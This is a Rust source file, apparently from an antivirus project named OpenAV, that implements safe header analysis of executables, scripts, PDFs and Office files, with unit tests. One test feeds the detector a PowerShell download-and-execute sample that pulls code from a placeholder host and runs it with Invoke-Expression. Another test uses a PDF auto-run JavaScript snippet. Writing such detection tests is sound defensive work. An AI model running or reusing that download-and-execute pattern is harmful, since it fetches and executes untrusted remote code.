//! Safe file format analysis for OpenAV.
//!
//! The analyzer inspects a bounded prefix of a file without executing it and
//! reports structural facts: identified format, entropy, executable headers,
//! script language, and suspicious characteristics. It never assigns a
//! malware verdict; weighted scoring belongs to `openav-heuristics`.
//!
//! All parsers are written against untrusted input: every offset is bounds
//! checked, counts are capped, and no allocation is proportional to a value
//! read from the file.

mod bytes;
mod document;
pub mod elf;
pub mod entropy;
mod error;
pub mod format;
pub mod indicator;
pub mod macho;
pub mod pe;
pub mod script;

use std::path::Path;

use serde::Serialize;

pub use elf::ElfInfo;
pub use error::AnalysisError;
pub use format::{ArchiveKind, FileFormat};
pub use indicator::{Indicator, IndicatorKind};
pub use macho::MachOInfo;
pub use pe::{PeInfo, PeSection};
pub use script::{ScriptDetectionSource, ScriptInfo, ScriptLanguage};

/// Result of analyzing a file header.
#[derive(Debug, Clone, Serialize)]
pub struct FileAnalysis {
    /// Identified container format.
    pub format: FileFormat,
    /// Full size of the file on disk, in bytes.
    pub file_size: u64,
    /// Number of leading bytes that were actually analyzed.
    pub header_len: usize,
    /// Shannon entropy of the analyzed bytes, in bits per byte.
    pub entropy: f64,
    /// Parsed PE header, when the file is a PE executable.
    #[serde(skip_serializing_if = "Option::is_none")]
    pub pe: Option<PeInfo>,
    /// Parsed ELF header, when the file is an ELF executable.
    #[serde(skip_serializing_if = "Option::is_none")]
    pub elf: Option<ElfInfo>,
    /// Parsed Mach-O header, when the file is a Mach-O image.
    #[serde(skip_serializing_if = "Option::is_none")]
    pub macho: Option<MachOInfo>,
    /// Script details, when the file looks like a script.
    #[serde(skip_serializing_if = "Option::is_none")]
    pub script: Option<ScriptInfo>,
    /// Suspicious or notable structural characteristics.
    pub indicators: Vec<Indicator>,
}

impl FileAnalysis {
    /// Returns `true` when any indicator of `kind` was recorded.
    #[must_use]
    pub fn has_indicator(&self, kind: IndicatorKind) -> bool {
        self.indicators
            .iter()
            .any(|indicator| indicator.kind == kind)
    }
}

/// Analyzes a bounded file header without filesystem access.
#[must_use]
pub fn analyze(header: &[u8], file_size: u64) -> FileAnalysis {
    analyze_inner(header, file_size, None)
}

/// Analyzes a bounded file header, using the path only as a format hint
/// (for example a `.ps1` extension for script identification).
#[must_use]
pub fn analyze_with_path(header: &[u8], file_size: u64, path: &Path) -> FileAnalysis {
    analyze_inner(header, file_size, Some(path))
}

fn analyze_inner(header: &[u8], file_size: u64, path: Option<&Path>) -> FileAnalysis {
    let format = format::identify(header);
    let entropy = entropy::shannon(header);
    let mut indicators = Vec::new();
    let mut pe = None;
    let mut elf = None;
    let mut macho = None;
    let mut script = None;

    match format {
        FileFormat::Pe => match pe::parse(header) {
            Ok(info) => {
                indicators.extend(pe::indicators(&info));
                pe = Some(info);
            }
            Err(error) => indicators.push(Indicator::new(
                IndicatorKind::MalformedExecutable,
                format!("PE header rejected: {error}"),
            )),
        },
        FileFormat::Elf => match elf::parse(header) {
            Ok(info) => {
                indicators.extend(elf::indicators(&info));
                elf = Some(info);
            }
            Err(error) => indicators.push(Indicator::new(
                IndicatorKind::MalformedExecutable,
                format!("ELF header rejected: {error}"),
            )),
        },
        FileFormat::MachO | FileFormat::MachOFat => match macho::parse(header) {
            Ok(info) => {
                indicators.extend(macho::indicators(&info));
                macho = Some(info);
            }
            Err(error) => indicators.push(Indicator::new(
                IndicatorKind::MalformedExecutable,
                format!("Mach-O header rejected: {error}"),
            )),
        },
        FileFormat::Text => {
            if let Some(analysis) = script::analyze(header, path) {
                indicators.extend(analysis.indicators);
                script = Some(analysis.info);
            }
        }
        FileFormat::Pdf => indicators.extend(document::analyze_pdf(header)),
        FileFormat::OleCompound => indicators.extend(document::analyze_ole(header)),
        _ => {}
    }

    FileAnalysis {
        format,
        file_size,
        header_len: header.len(),
        entropy,
        pe,
        elf,
        macho,
        script,
        indicators,
    }
}

#[cfg(test)]
mod fixtures;

#[cfg(test)]
mod tests {
    use super::{IndicatorKind, analyze, analyze_with_path};
    use crate::ScriptLanguage;
    use crate::format::FileFormat;
    use std::path::Path;

    #[test]
    fn identifies_and_parses_pe() {
        let data = super::fixtures::pe_executable();
        let analysis = analyze(&data, data.len() as u64);
        assert_eq!(analysis.format, FileFormat::Pe);
        let pe = analysis.pe.as_ref().expect("PE header should parse");
        assert_eq!(pe.machine_name(), "x86-64");
        assert_eq!(pe.section_count(), 3);
        assert!(analysis.has_indicator(IndicatorKind::PeWritableExecutableSection));
        assert!(analysis.has_indicator(IndicatorKind::PeHighEntropySection));
    }

    #[test]
    fn identifies_and_parses_elf() {
        let data = super::fixtures::elf64_with_wx_segments();
        let analysis = analyze(&data, data.len() as u64);
        assert_eq!(analysis.format, FileFormat::Elf);
        let elf = analysis.elf.as_ref().expect("ELF header should parse");
        assert_eq!(elf.machine_name(), "x86-64");
        assert!(analysis.has_indicator(IndicatorKind::ElfWritableExecutableSegment));
        assert!(analysis.has_indicator(IndicatorKind::ElfExecutableStack));
    }

    #[test]
    fn identifies_and_parses_macho() {
        let data = super::fixtures::macho64(2, 16);
        let analysis = analyze(&data, data.len() as u64);
        assert_eq!(analysis.format, FileFormat::MachO);
        let macho = analysis.macho.as_ref().expect("Mach-O header should parse");
        assert_eq!(macho.cpu_name(), "ARM64");
        assert!(analysis.indicators.is_empty());
    }

    #[test]
    fn flags_malformed_macho() {
        let data = super::fixtures::macho64(0, 0);
        let analysis = analyze(&data, data.len() as u64);
        assert!(analysis.has_indicator(IndicatorKind::MachOMalformed));
    }

    #[test]
    fn script_analysis_uses_extension_and_reports_indicators() {
        let content = br#"$c = New-Object Net.WebClient
$payload = $c.DownloadString('http://example.invalid/x')
Invoke-Expression $payload"#;
        let analysis = analyze_with_path(content, content.len() as u64, Path::new("sample.ps1"));
        assert_eq!(
            analysis.script.as_ref().unwrap().language,
            ScriptLanguage::PowerShell
        );
        assert!(analysis.has_indicator(IndicatorKind::ScriptObfuscation));
        assert!(analysis.has_indicator(IndicatorKind::ScriptSuspiciousApi));
        assert!(analysis.has_indicator(IndicatorKind::ScriptDownloadExecute));
    }

    #[test]
    fn plain_text_is_not_treated_as_a_script() {
        let content = b"README: call eval() only on trusted input.";
        let analysis = analyze(content, content.len() as u64);
        assert_eq!(analysis.format, FileFormat::Text);
        assert!(analysis.script.is_none());
        assert!(analysis.indicators.is_empty());
    }

    #[test]
    fn pdf_analysis_reports_document_indicators() {
        let content =
            b"%PDF-1.7\n1 0 obj << /OpenAction << /S /JavaScript /JS (app.alert(1)) >> >>";
        let analysis = analyze(content, content.len() as u64);
        assert_eq!(analysis.format, FileFormat::Pdf);
        assert!(analysis.has_indicator(IndicatorKind::PdfJavaScript));
        assert!(analysis.has_indicator(IndicatorKind::PdfAutoAction));
    }

    #[test]
    fn ole_analysis_reports_macros() {
        let mut content = vec![0xd0, 0xcf, 0x11, 0xe0, 0xa1, 0xb1, 0x1a, 0xe1];
        content.extend("VBA".encode_utf16().flat_map(u16::to_le_bytes));
        let analysis = analyze(&content, content.len() as u64);
        assert_eq!(analysis.format, FileFormat::OleCompound);
        assert!(analysis.has_indicator(IndicatorKind::OfficeMacros));
    }

    #[test]
    fn empty_input_is_handled() {
        let analysis = analyze(&[], 0);
        assert_eq!(analysis.format, FileFormat::Text);
        assert_eq!(analysis.entropy, 0.0);
        assert_eq!(analysis.header_len, 0);
    }

    #[test]
    fn parsers_survive_random_input() {
        // Deterministic xorshift feed: every parser must return instead of
        // panicking on arbitrary bytes.
        let mut state = 0x9e37_79b9_7f4a_7c15u64;
        for length in [
            0usize, 1, 2, 3, 4, 7, 8, 15, 16, 31, 32, 63, 64, 65, 100, 257, 512, 1024,
        ] {
            for _ in 0..32 {
                let mut data = vec![0u8; length];
                for byte in &mut data {
                    state ^= state << 13;
                    state ^= state >> 7;
                    state ^= state << 17;
                    *byte = (state >> 24) as u8;
                }
                let _ = analyze(&data, length as u64);
                let _ = crate::pe::parse(&data);
                let _ = crate::elf::parse(&data);
                let _ = crate::macho::parse(&data);
            }
        }
    }
}
